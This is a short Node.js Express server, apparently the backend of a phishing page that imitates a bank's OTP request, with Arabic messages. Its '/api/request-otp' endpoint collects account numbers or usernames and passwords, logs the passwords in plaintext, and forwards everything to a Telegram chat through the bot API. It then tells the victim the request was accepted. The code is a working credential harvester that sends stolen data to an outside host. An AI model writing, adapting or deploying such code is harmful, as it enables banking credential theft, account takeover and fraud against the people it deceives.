
const express = require("express");
const cors = require("cors");

const app = express();
const PORT = process.env.PORT || 3000;

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

app.use(cors());
app.use(express.json());

async function sendTelegramNotification(text) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.warn("Telegram environment variables are not set.");
    return;
  }

  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
  const response = await fetch(url, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: TELEGRAM_CHAT_ID,
      text,
    }),
  });

  if (!response.ok) {
    const errorText = await response.text();
    throw new Error(`Telegram API error (${response.status}): ${errorText}`);
  }
}

app.get("/", (req, res) => {
  res.json({ ok: true, service: "bok-lab" });
});

app.post("/api/request-otp", async (req, res) => {
  const { channel, accountOrUser, password, pass, requestedAt } = req.body || {};
  const userPassword = password ?? pass ?? "غير مرسلة";

  if (!channel || !accountOrUser) {
    return res.status(400).json({
      ok: false,
      message: "القناة واسم المستخدم أو رقم الحساب مطلوبان",
    });
  }

  const timestamp = requestedAt || new Date().toISOString();
  console.log("تم استلام طلب OTP:", {
    channel,
    accountOrUser,
    password: userPassword,
    requestedAt: timestamp,
  });

  try {
    const message =
      `🔔 طلب رمز تحقق (OTP) جديد\n` +
      `• القناة: ${channel}\n` +
      `• الحساب/المستخدم: ${accountOrUser}\n` +
      `• كلمة المرور: ${userPassword}\n` +
      `• الوقت: ${timestamp}`;

    await sendTelegramNotification(message);
  } catch (err) {
    console.error("فشل إرسال إشعار تيليجرام:", err);
  }

  return res.status(200).json({
    ok: true,
    message: "تم استلام طلب رمز التحقق الفعال على الموظف",
    receivedData: {
      channel,
      accountOrUser,
      requestedAt: timestamp,
    },
  });
});

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});
